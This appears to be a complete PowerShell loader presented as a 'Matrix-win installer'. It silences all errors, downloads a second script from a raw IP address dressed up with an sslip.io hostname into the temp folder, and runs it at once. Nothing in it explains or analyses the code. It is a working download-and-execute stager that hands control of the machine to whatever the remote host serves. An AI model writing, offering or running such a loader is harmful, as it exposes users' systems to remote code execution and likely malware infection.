# Matrix-win installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Matrix-win loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Matrix-win.ps1' -OutFile $p
& $p
